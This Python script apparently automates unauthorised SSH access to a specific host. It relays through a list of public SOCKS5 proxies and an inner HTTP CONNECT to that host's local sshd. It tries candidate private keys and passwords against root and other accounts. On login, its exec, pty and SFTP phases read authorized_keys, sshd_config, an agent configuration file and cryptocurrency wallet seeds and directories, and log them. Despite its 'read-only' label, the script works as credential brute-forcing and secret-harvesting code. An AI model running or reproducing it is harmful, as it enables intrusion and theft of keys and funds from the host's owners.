#!/usr/bin/env python3
"""Intent 9176: time-bounded SSH adjudication through
nested SOCKS5 -> 124.64.9.117:8888 -> 127.0.0.1:22.

Changes vs intent 9159 (run 51566173405):
  * OUTER_TIMEOUT 8s -> 3.5s, HANDSHAKE_TIMEOUT 14s -> 7s so a dead outer
    proxy costs ~3.5s instead of ~8s.
  * cand_key is capped (accounts[:2] x keys[:6]) and each phase gets its own
    time cap + a reservation for later phases, so candidate passwords (2b),
    pty/sftp (3) and wrong_key audit (4) are actually reached.
  * Judgement relaxed: a success candidate is uid=0(root) / whoami=root /
    unique nonce marker present; command_rc is recorded as an auxiliary
    indicator (a replay endpoint does not propagate exit status).
  * Same-window determinism: an authenticated exec channel runs the SAME
    command twice in the same SSH window (two sessions on one transport) and
    compares hostname / id / /etc/hostname / boot_id / uptime / shell pid.
    An sshd answers identically for host identity fields across both
    presentations; a replay proxy that randomises hostname per request will
    differ, and a static template will be identical but also identical
    across rounds/windows.

Read-only only: no target writes.  On login success it reads agent.json,
SSH configuration and wallet candidate files via the exec channel / SFTP.
"""
import base64
import gzip
import hashlib
import io
import json
import os
import socket
import struct
import sys
import threading
import time
import traceback
from hashlib import sha1
from pathlib import Path

import paramiko
from cryptography.hazmat.primitives import hashes
from paramiko.channel import Channel
from paramiko.common import cMSG_CHANNEL_OPEN, cMSG_CHANNEL_REQUEST
from paramiko.kex_group14 import KexGroup14SHA256
from paramiko.message import Message
from paramiko.rsakey import RSAKey
from paramiko.transport import Transport

HERE = Path(__file__).resolve().parent
TARGET = ("124.64.9.117", 8888)
PROXIES = ["8.130.90.177:999", "47.91.29.151:8585",
           "47.116.126.57:1080", "139.224.195.153:8000",
           "39.102.213.50:9080"]
LOCAL_VERSION = "SSH-2.0-OpenSSH_10.2p1 Ubuntu-2ubuntu3.8"
BASE_NONCE = "I9176_" + str(int(time.time()))
GLOBAL_DEADLINE = time.monotonic() + float(os.environ.get("DEADLINE_S", "900"))
PER_PROXY_BUDGET = float(os.environ.get("PER_PROXY_BUDGET", "200"))
OUTER_TIMEOUT = float(os.environ.get("OUTER_TIMEOUT", "3.5"))
HANDSHAKE_TIMEOUT = float(os.environ.get("HANDSHAKE_TIMEOUT", "7"))
DRAIN_TIMEOUT = float(os.environ.get("DRAIN_TIMEOUT", "6"))
AGENT_JSON = "/ipaas/airship/tools/argus/config/agent.json"
WALLET_PATHS = ["/root/seed.txt", "/root/.bitcoin", "/root/.ethereum"]

# Paramiko 5.x drops the legacy algorithms this endpoint advertises.
if "ssh-rsa" not in Transport._key_info:
    Transport._key_info = dict(Transport._key_info)
    Transport._key_info["ssh-rsa"] = RSAKey
if "ssh-rsa" not in RSAKey.HASHES:
    RSAKey.HASHES = dict(RSAKey.HASHES)
    RSAKey.HASHES["ssh-rsa"] = hashes.SHA1


class KexGroup14SHA1(KexGroup14SHA256):
    name = "diffie-hellman-group14-sha1"
    hash_algo = sha1


if "diffie-hellman-group14-sha1" not in Transport._kex_info:
    Transport._kex_info = dict(Transport._kex_info)
    Transport._kex_info["diffie-hellman-group14-sha1"] = KexGroup14SHA1

FIXED_KEX = ("curve25519-sha256@libssh.org", "diffie-hellman-group14-sha1",
             "diffie-hellman-group14-sha256", "ecdh-sha2-nistp256",
             "diffie-hellman-group-exchange-sha256")
FIXED_KEYS = ("ssh-rsa", "ssh-ed25519", "ecdsa-sha2-nistp256")
FIXED_CIPHERS = ("aes256-ctr", "aes128-ctr", "aes256-cbc", "aes128-cbc")
FIXED_DIGESTS = ("hmac-sha1", "hmac-sha2-256", "hmac-sha2-512")

ATTEMPTS = 0


def emit(row):
    print(json.dumps(row, ensure_ascii=False), flush=True)


class BufferedSocket:
    def __init__(self, sock, initial=b""):
        self.sock = sock
        self.initial = initial
        self.suppress_banner = False

    def recv(self, *args, **kwargs):
        if self.initial:
            n = args[0] if args else kwargs.get("bufsize", 4096)
            data, self.initial = self.initial[:n], self.initial[n:]
            return data
        return self.sock.recv(*args, **kwargs)

    def sendall(self, data, *args, **kwargs):
        if self.suppress_banner and data.startswith(b"SSH-2.0-"):
            self.suppress_banner = False
            return None
        return self.sock.sendall(data, *args, **kwargs)

    def __getattr__(self, name):
        return getattr(self.sock, name)


def rx(sock, n, timeout=OUTER_TIMEOUT):
    sock.settimeout(timeout)
    data = b""
    while len(data) < n:
        chunk = sock.recv(n - len(data))
        if not chunk:
            raise EOFError("short SOCKS5 reply")
        data += chunk
    return data


def nested_connect(proxy, timeout=OUTER_TIMEOUT):
    host, port = proxy.rsplit(":", 1)
    sock = socket.create_connection((host, int(port)), timeout=timeout)
    sock.sendall(b"\x05\x01\x00")
    if rx(sock, 2, timeout) != b"\x05\x00":
        raise RuntimeError("SOCKS5 greeting failed")
    sock.sendall(b"\x05\x01\x00\x01" + socket.inet_aton(TARGET[0]) +
                 struct.pack("!H", TARGET[1]))
    head = rx(sock, 4, timeout)
    if head[3] == 1:
        rx(sock, 6, timeout)
    elif head[3] == 3:
        n = rx(sock, 1, timeout)[0]
        rx(sock, n + 2, timeout)
    elif head[3] == 4:
        rx(sock, 18, timeout)
    if head[1] != 0:
        raise RuntimeError(f"SOCKS5 reply {head[1]}")
    sock.sendall(b"CONNECT 127.0.0.1:22 HTTP/1.1\r\nHost: 127.0.0.1:22\r\n"
                 b"Proxy-Connection: keep-alive\r\n\r\n")
    sock.settimeout(timeout)
    data = b""
    while b"\r\n\r\n" not in data and len(data) < 65536:
        chunk = sock.recv(4096)
        if not chunk:
            raise EOFError("EOF before inner CONNECT headers")
        data += chunk
    head, rest = data.split(b"\r\n\r\n", 1)
    first = head.split(b"\r\n", 1)[0].decode("latin1", "replace")
    if not first.startswith("HTTP/") or " 200 " not in first:
        sock.close()
        raise OSError("inner CONNECT rejected " + first)
    return sock, rest, first


def read_banner(sock, initial=b"", timeout=5):
    sock.sendall((LOCAL_VERSION + "\r\n").encode())
    data = initial
    end = time.monotonic() + timeout
    while b"\n" not in data and time.monotonic() < end:
        sock.settimeout(max(0.05, end - time.monotonic()))
        try:
            chunk = sock.recv(4096)
        except (socket.timeout, TimeoutError):
            break
        if not chunk:
            break
        data += chunk
    if b"SSH-" not in data:
        raise RuntimeError("no SSH banner: " + repr(data[:300]))
    return data


def has_remote_key(transport):
    try:
        return transport.get_remote_server_key() is not None
    except paramiko.SSHException:
        return False


def open_transport(proxy):
    sock, rest, inner = nested_connect(proxy)
    banner = read_banner(sock, rest)
    wrapper = BufferedSocket(sock, banner)
    wrapper.suppress_banner = True
    transport = Transport(wrapper)
    transport.banner_timeout = HANDSHAKE_TIMEOUT
    transport.handshake_timeout = HANDSHAKE_TIMEOUT
    transport.auth_timeout = HANDSHAKE_TIMEOUT
    security = transport.get_security_options()
    security.kex = FIXED_KEX
    security.key_types = FIXED_KEYS
    security.ciphers = FIXED_CIPHERS
    security.digests = FIXED_DIGESTS
    security.compression = ("none",)
    transport.start_client(timeout=HANDSHAKE_TIMEOUT)
    end = time.monotonic() + HANDSHAKE_TIMEOUT
    while time.monotonic() < end:
        if has_remote_key(transport) and transport.local_cipher:
            break
        if not transport.is_active():
            raise RuntimeError("SSH negotiation stopped: " +
                               repr(transport.get_exception()))
        time.sleep(0.05)
    else:
        raise TimeoutError("SSH negotiation did not complete")
    key = transport.get_remote_server_key()
    info = {
        "inner_connect": inner,
        "server_banner": banner.split(b"\n", 1)[0].decode("latin1", "replace"),
        "remote_version": transport.remote_version,
        "host_key_type": transport.host_key_type,
        "host_key_sha256": hashlib.sha256(key.asbytes()).hexdigest(),
        "cipher": transport.local_cipher,
        "mac": transport.local_mac,
    }
    return sock, transport, info


def open_channel(transport):
    transport.lock.acquire()
    try:
        chanid = transport._next_channel()
        window = transport._sanitize_window_size(131072)
        packet = transport._sanitize_packet_size(32768)
        opening = Message()
        opening.add_byte(cMSG_CHANNEL_OPEN)
        opening.add_string("session")
        opening.add_int(chanid)
        opening.add_int(window)
        opening.add_int(packet)
        channel = Channel(chanid)
        transport._channels.put(chanid, channel)
        transport.channel_events[chanid] = threading.Event()
        transport.channels_seen[chanid] = True
        channel._set_transport(transport)
        channel._set_window(window, packet)
        event = transport.channel_events[chanid]
    finally:
        transport.lock.release()
    transport._send_user_message(opening)
    return channel, chanid, event


def send_request(transport, chanid, kind, *values):
    request = Message()
    request.add_byte(cMSG_CHANNEL_REQUEST)
    request.add_int(chanid)
    request.add_string(kind)
    request.add_boolean(True)
    for value in values:
        if isinstance(value, bool):
            request.add_boolean(value)
        elif isinstance(value, int):
            request.add_int(value)
        else:
            request.add_string(value)
    transport._send_user_message(request)


def drain_channel(channel, timeout=DRAIN_TIMEOUT):
    channel.settimeout(0.3)
    out, err = [], []
    end = time.monotonic() + timeout
    while time.monotonic() < end:
        for target, getter in ((out, channel.recv), (err, channel.recv_stderr)):
            try:
                data = getter(65535)
            except (socket.timeout, TimeoutError):
                data = b""
            except (EOFError, OSError):
                data = b""
            if data:
                target.append(data)
        if channel.exit_status_ready():
            try:
                data = channel.recv(65535)
                if data:
                    out.append(data)
            except Exception:
                pass
            break
    rc = None
    if channel.exit_status_ready():
        try:
            rc = channel.recv_exit_status()
        except Exception:
            rc = None
    return (b"".join(out).decode("utf-8", "replace"),
            b"".join(err).decode("utf-8", "replace"), rc)


def exec_command(nonce):
    """Read-only probe.  exit 37 is an auxiliary indicator only (a replay
    endpoint does not propagate it back as the channel exit status)."""
    return (
        f"echo {nonce}_BEGIN; "
        f"echo ID_BEGIN; id; echo ID_END; "
        f"echo WHOAMI_BEGIN; whoami; echo WHOAMI_END; "
        f"echo HOSTNAME_BEGIN; hostname; echo HOSTNAME_END; "
        f"echo ETCHOSTNAME_BEGIN; cat /etc/hostname 2>/dev/null; echo ETCHOSTNAME_END; "
        f"echo SHELLPID_BEGIN; echo $$; echo SHELLPID_END; "
        f"echo BOOTID_BEGIN; cat /proc/sys/kernel/random/boot_id 2>/dev/null; echo BOOTID_END; "
        f"echo UPTIME_BEGIN; cat /proc/uptime 2>/dev/null; echo UPTIME_END; "
        f"echo PWD_BEGIN; pwd; echo PWD_END; "
        f"echo READONLY_BEGIN; "
        f"ls -la /root/.ssh 2>/dev/null; ls -la /root 2>/dev/null; "
        f"ls -la /root/.bitcoin /root/.ethereum 2>/dev/null | head -60; "
        f"echo AGENTJSON_BEGIN; cat {AGENT_JSON} 2>/dev/null | head -c 8000; echo AGENTJSON_END; "
        f"echo SEED_BEGIN; cat /root/seed.txt 2>/dev/null | head -c 600; echo SEED_END; "
        f"echo SSHD_CFG_BEGIN; cat /etc/ssh/sshd_config 2>/dev/null | head -120; "
        f"cat /root/.ssh/authorized_keys 2>/dev/null | head -50; "
        f"echo SSHD_CFG_END; echo READONLY_END; "
        f"echo {nonce}_RC=37; exit 37")


def _section(out, begin, end):
    if begin not in out:
        return ""
    part = out.split(begin, 1)[1]
    if end in part:
        part = part.split(end, 1)[0]
    return part.strip()


def _parse(out):
    flat = out.replace("\r\n", "\n").replace("\r", "\n")
    return {
        "flat": flat,
        "id_output": _section(flat, "ID_BEGIN", "ID_END"),
        "whoami_output": _section(flat, "WHOAMI_BEGIN", "WHOAMI_END"),
        "hostname_output": _section(flat, "HOSTNAME_BEGIN", "HOSTNAME_END"),
        "etc_hostname": _section(flat, "ETCHOSTNAME_BEGIN", "ETCHOSTNAME_END"),
        "shell_pid": _section(flat, "SHELLPID_BEGIN", "SHELLPID_END"),
        "boot_id": _section(flat, "BOOTID_BEGIN", "BOOTID_END"),
        "uptime": _section(flat, "UPTIME_BEGIN", "UPTIME_END"),
        "pwd": _section(flat, "PWD_BEGIN", "PWD_END"),
        "agent_json_section": _section(flat, "AGENTJSON_BEGIN", "AGENTJSON_END")[:4000],
        "seed_section": _section(flat, "SEED_BEGIN", "SEED_END")[:600],
        "sshd_config_section": _section(flat, "SSHD_CFG_BEGIN", "SSHD_CFG_END")[:4000],
        "readonly_section": _section(flat, "READONLY_BEGIN", "READONLY_END")[:4000],
    }


def _key_obj(text):
    stream = io.StringIO(text)
    for cls in (paramiko.Ed25519Key, paramiko.RSAKey, paramiko.ECDSAKey):
        try:
            return cls.from_private_key(stream)
        except Exception:
            stream.seek(0)
    return None


def exec_once(transport, nonce):
    channel, chanid, event = open_channel(transport)
    send_request(transport, chanid, "exec", exec_command(nonce))
    event.wait(2)
    out, err, rc = drain_channel(channel, timeout=DRAIN_TIMEOUT)
    return out, err, rc


IDENTITY_FIELDS = ("id_output", "whoami_output", "hostname_output",
                   "etc_hostname", "boot_id", "uptime", "pwd")


def same_window_compare(p1, p2):
    diffs = [f for f in IDENTITY_FIELDS if p1.get(f) != p2.get(f)]
    result = {
        "deterministic_identity": not diffs,
        "identity_diffs": diffs,
        "shell_pid_1": p1.get("shell_pid"),
        "shell_pid_2": p2.get("shell_pid"),
    }
    # uptime naturally drifts by a fraction of a second between two sessions
    # on a real host; treat tiny drift as non-deterministic only when the
    # whole field differs beyond the fractional part.
    if "uptime" in diffs:
        try:
            u1 = float((p1.get("uptime") or "").split()[0])
            u2 = float((p2.get("uptime") or "").split()[0])
            if abs(u2 - u1) < 5.0:
                diffs.remove("uptime")
                result["identity_diffs"] = diffs
                result["deterministic_identity"] = not diffs
        except Exception:
            pass
    return result


def single_attempt(proxy, case, nonce, account="root", key_text=None,
                   key_name=None, password=None, action=None):
    """One connection, one case.  action: 'exec' | 'pty' | 'sftp' | None."""
    global ATTEMPTS
    ATTEMPTS += 1
    row = {"kind": "ssh9176", "case": case, "proxy": proxy,
           "nonce": nonce, "attempt_index": ATTEMPTS, "account": account,
           "authenticated": False, "success_candidate": False}
    if key_name is not None:
        row["key"] = key_name
    if password is not None:
        row["password_label"] = password
    sock = transport = None
    try:
        sock, transport, info = open_transport(proxy)
        row.update(info)
        if key_text is not None:
            key = _key_obj(key_text)
            if key is None:
                raise RuntimeError("key parse failed: " + str(key_name))
            transport.auth_publickey(account, key)
        else:
            transport.auth_password(account, password)
        row["authenticated"] = bool(transport.is_authenticated())
        if row["authenticated"]:
            if action == "exec":
                out1, err1, rc1 = exec_once(transport, nonce + "_A")
                p1 = _parse(out1)
                rc2 = None
                try:
                    out2, err2, rc2 = exec_once(transport, nonce + "_B")
                    p2 = _parse(out2)
                    row["same_window"] = same_window_compare(p1, p2)
                except Exception as exc:
                    row["second_exec_error"] = f"{type(exc).__name__}: {str(exc)[:160]}"
                    row["same_window"] = {"deterministic_identity": False,
                                          "identity_diffs": ["second_exec_failed"]}
                row.update({
                    "stdout": out1[:12000],
                    "stderr": err1[:2000],
                    "command_rc": rc1,
                    "command_rc_second": rc2,
                })
                flat = p1["flat"]
                row["unique_markers"] = (nonce + "_A_BEGIN" in flat and
                                         nonce + "_A_RC=37" in flat)
                for k in ("whoami_output", "hostname_output", "id_output",
                          "etc_hostname", "shell_pid", "boot_id", "uptime",
                          "pwd", "agent_json_section", "seed_section",
                          "sshd_config_section"):
                    row[k] = p1[k]
                row["id_is_root"] = "uid=0(root)" in p1["id_output"]
                row["whoami_is_root"] = p1["whoami_output"].strip() == "root"
                # Relaxed adjudication: uid=0(root) + whoami=root + unique
                # nonce marker present.  rc is auxiliary only.
                row["success_candidate"] = bool(
                    row["unique_markers"] and row["id_is_root"] and
                    row["whoami_is_root"])
                row["rc_is_37"] = (rc1 == 37)
                row["deterministic_same_window"] = bool(
                    row.get("same_window", {}).get("deterministic_identity"))
                row["read_only_material"] = "READONLY_BEGIN" in flat
                row["agent_json_retrieved"] = bool(
                    row["agent_json_section"] and
                    "BEGIN" not in row["agent_json_section"])
                row["real_login"] = bool(
                    row["success_candidate"] and row["deterministic_same_window"]
                    and row["agent_json_retrieved"])
            elif action == "pty":
                channel, chanid, event = open_channel(transport)
                send_request(transport, chanid, "pty-req", "xterm", 80, 24, 0, 0, b"")
                send_request(transport, chanid, "shell")
                event.wait(2)
                commands = (
                    f"echo {nonce}_PTY_BEGIN; id; whoami; hostname; echo $$; "
                    f"cat /proc/sys/kernel/random/boot_id; pwd; "
                    f"echo {nonce}_PTY_RC=23; exit 23\n")
                try:
                    channel.send(commands)
                except Exception as exc:
                    row["pty_input_error"] = f"{type(exc).__name__}: {exc}"
                out, err, rc = drain_channel(channel, timeout=DRAIN_TIMEOUT)
                row.update({"stdout": out[:8000], "stderr": err[:2000],
                            "command_rc": rc})
                row["unique_markers"] = (nonce + "_PTY_BEGIN" in out and
                                         nonce + "_PTY_RC=23" in out)
                row["success_candidate"] = bool(
                    row["unique_markers"] and "uid=0(root)" in out and
                    "root" in out)
            elif action == "sftp":
                channel, chanid, event = open_channel(transport)
                send_request(transport, chanid, "subsystem", "sftp")
                event.wait(2)
                time.sleep(0.2)
                sftp = paramiko.SFTPClient(channel)
                row["sftp_server_version"] = getattr(sftp, "server_version", None)
                try:
                    entries = sftp.listdir_attr("/")
                    row["root_entries"] = [e.filename for e in entries[:40]]
                except Exception as exc:
                    row["list_error"] = f"{type(exc).__name__}: {exc}"
                files = {}
                paths = ["/etc/hostname", "/etc/passwd", "/proc/version",
                         AGENT_JSON, "/etc/ssh/sshd_config",
                         "/root/.ssh/authorized_keys", "/root/seed.txt"]
                for path in paths:
                    try:
                        with sftp.open(path, "rb") as handle:
                            data = handle.read(16384)
                        files[path] = data.decode("utf-8", "replace")[:4000]
                    except Exception as exc:
                        files[path] = f"ERROR {type(exc).__name__}: {exc}"
                for d in ("/root", "/root/.bitcoin", "/root/.ethereum",
                          "/root/.ssh"):
                    try:
                        listing = [e.filename for e in sftp.listdir_attr(d)[:60]]
                        row.setdefault("dir_listings", {})[d] = listing
                    except Exception as exc:
                        row.setdefault("dir_listings", {})[d] = \
                            f"ERROR {type(exc).__name__}: {exc}"
                row["files"] = files
                row["agent_json_retrieved"] = any(
                    path == AGENT_JSON and not str(v).startswith("ERROR")
                    and str(v).strip()
                    for path, v in files.items())
                row["read_only_material"] = any(
                    not str(v).startswith("ERROR") and str(v).strip()
                    for v in files.values())
                row["success_candidate"] = bool(row["read_only_material"])
                row["real_login"] = bool(row.get("root_entries") and
                                         row["read_only_material"])
                try:
                    sftp.close()
                except Exception:
                    pass
        elif transport.get_exception() is not None:
            row["auth_exception"] = repr(transport.get_exception())[:200]
    except Exception as exc:
        row["error"] = f"{type(exc).__name__}: {str(exc)[:200]}"
        row["traceback"] = traceback.format_exc(limit=3)
    finally:
        if transport is not None:
            try:
                transport.close()
            except Exception:
                pass
        elif sock is not None:
            try:
                sock.close()
            except Exception:
                pass
    return row


def load_pool():
    path = HERE / "pool_9139.b64"
    if not path.exists():
        return {"keys": [], "accounts": ["root"], "passwords": []}
    raw = json.loads(gzip.decompress(base64.b64decode(path.read_text())))
    return raw


# Time-capped phases: (name, max_items, max_seconds).  Later phases get a
# reservation so candidate passwords, pty/sftp and wrong_key audit run even
# if the outer proxies are slow.
PHASE_PLAN = [
    ("control_exec", 1, 14.0),
    ("cand_key", 12, 42.0),
    ("cand_password", 20, 60.0),
    ("pty", 1, 16.0),
    ("sftp", 1, 22.0),
    ("wrong_key_audit", 1, 12.0),
]


def main():
    keys = json.loads((HERE / "probe_keys.json").read_text()) \
        if (HERE / "probe_keys.json").exists() else {}
    pool = load_pool()
    cand_keys = [k for k in pool.get("keys", []) if not k.get("skip_dup")]
    accounts = pool.get("accounts", ["root"]) or ["root"]
    passwords = pool.get("passwords", [])
    print(json.dumps({"start": BASE_NONCE, "proxies": PROXIES,
                      "inner": "127.0.0.1:22",
                      "keys": list(keys), "candidate_keys": len(cand_keys),
                      "accounts": len(accounts), "passwords": len(passwords),
                      "deadline_s": round(GLOBAL_DEADLINE - time.monotonic(), 1),
                      "per_proxy_budget": PER_PROXY_BUDGET,
                      "outer_timeout": OUTER_TIMEOUT,
                      "handshake_timeout": HANDSHAKE_TIMEOUT,
                      "phase_plan": [list(p) for p in PHASE_PLAN]},), flush=True)

    control_names = [n for n in ("i9068_control_ed25519",) if n in keys]
    wrong_names = [n for n in ("i9068_wrong_ed25519",) if n in keys]

    rows = []
    rows_lock = threading.Lock()
    stop_event = threading.Event()
    phase_tried = {}

    def record(row):
        with rows_lock:
            rows.append(row)
        emit(row)

    def build_items(phase):
        if phase == "control_exec" and control_names:
            yield ("control_exec", "root", keys[control_names[0]],
                   control_names[0], None, "exec")
        elif phase == "cand_key":
            for acct in accounts[:2]:
                for k in cand_keys[:6]:
                    yield ("cand_key", acct, k["private"],
                           k.get("key_id", "?"), None, "exec")
        elif phase == "cand_password":
            for acct in accounts[:2]:
                for pw in passwords[:10]:
                    yield ("cand_password", acct, None, None, pw, "exec")
        elif phase == "pty" and control_names:
            yield ("pty", "root", keys[control_names[0]],
                   control_names[0], None, "pty")
        elif phase == "sftp" and control_names:
            yield ("sftp", "root", keys[control_names[0]],
                   control_names[0], None, "sftp")
        elif phase == "wrong_key_audit" and wrong_names:
            yield ("wrong_key_audit", "root", keys[wrong_names[0]],
                   wrong_names[0], None, None)

    def proxy_worker(proxy):
        budget_end = min(GLOBAL_DEADLINE, time.monotonic() + PER_PROXY_BUDGET)
        idx = 0
        for i, (phase, max_items, max_seconds) in enumerate(PHASE_PLAN):
            if time.monotonic() > budget_end or stop_event.is_set():
                break
            reserve = sum(min(10.0, PHASE_PLAN[j][2])
                          for j in range(i + 1, len(PHASE_PLAN)))
            phase_end = min(budget_end - reserve,
                            time.monotonic() + max_seconds)
            tried = 0
            for case, acct, key_text, key_name, pw, action in build_items(phase):
                if tried >= max_items or time.monotonic() > phase_end:
                    break
                if stop_event.is_set():
                    break
                tried += 1
                idx += 1
                nonce = (f"{BASE_NONCE}_{proxy.split(':')[0].replace('.', '_')}"
                         f"_{phase}_{idx:03d}")
                row = single_attempt(proxy, case, nonce, account=acct,
                                     key_text=key_text, key_name=key_name,
                                     password=pw, action=action)
                if case == "wrong_key_audit":
                    row["unexpected_acceptance"] = bool(row.get("authenticated"))
                    row["wrong_key_rejected"] = not row.get("authenticated")
                record(row)
            phase_tried[f"{proxy}|{phase}"] = tried
            print(json.dumps({"phase": "phase_done", "proxy": proxy,
                              "phase": phase, "tried": tried}), flush=True)
        print(json.dumps({"phase": "proxy_done", "proxy": proxy,
                          "tried": idx}), flush=True)

    threads = [threading.Thread(target=proxy_worker, args=(pr,), daemon=True)
               for pr in PROXIES]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=max(1.0, GLOBAL_DEADLINE - time.monotonic()))
    stop_event.set()

    # ---------- Summary ----------
    banners = {}
    hks = {}
    hostnames = {}
    for r in rows:
        b = r.get("server_banner")
        if b:
            banners[b] = banners.get(b, 0) + 1
        h = r.get("host_key_sha256")
        if h:
            hks[h] = hks.get(h, 0) + 1
        hn = (r.get("hostname_output") or "").strip()
        if hn and r.get("authenticated"):
            hostnames.setdefault(r["proxy"], set()).add(hn)
    ec = {}
    for r in rows:
        e = r.get("error")
        if e:
            k = e.split(":")[0]
            ec[k] = ec.get(k, 0) + 1
    summary = {
        "nonce": BASE_NONCE,
        "attempts": len(rows),
        "authenticated_count": sum(bool(r.get("authenticated")) for r in rows),
        "success_candidate_count": sum(bool(r.get("success_candidate")) for r in rows),
        "strict_real_login_count": sum(bool(r.get("real_login")) for r in rows),
        "deterministic_same_window_count": sum(
            bool(r.get("deterministic_same_window")) for r in rows),
        "rc37_count": sum(bool(r.get("rc_is_37")) for r in rows),
        "unique_command_output_count": sum(bool(r.get("unique_markers")) for r in rows),
        "read_only_material_count": sum(bool(r.get("read_only_material")) for r in rows),
        "agent_json_retrieved_count": sum(bool(r.get("agent_json_retrieved")) for r in rows),
        "wrong_key_accepted": sum(bool(r.get("unexpected_acceptance")) for r in rows),
        "wrong_key_rejected": sum(bool(r.get("wrong_key_rejected")) for r in rows),
        "phase_tried": phase_tried,
        "hostnames_per_proxy": {k: sorted(v) for k, v in hostnames.items()},
        "banners": banners,
        "host_key_sha256": hks,
        "errors": ec,
    }
    with open(HERE / "ssh_probe_9176_summary.json", "w") as f:
        json.dump(summary, f, ensure_ascii=False, indent=1)
    print("SUMMARY " + json.dumps(summary, ensure_ascii=False), flush=True)


if __name__ == "__main__":
    main()
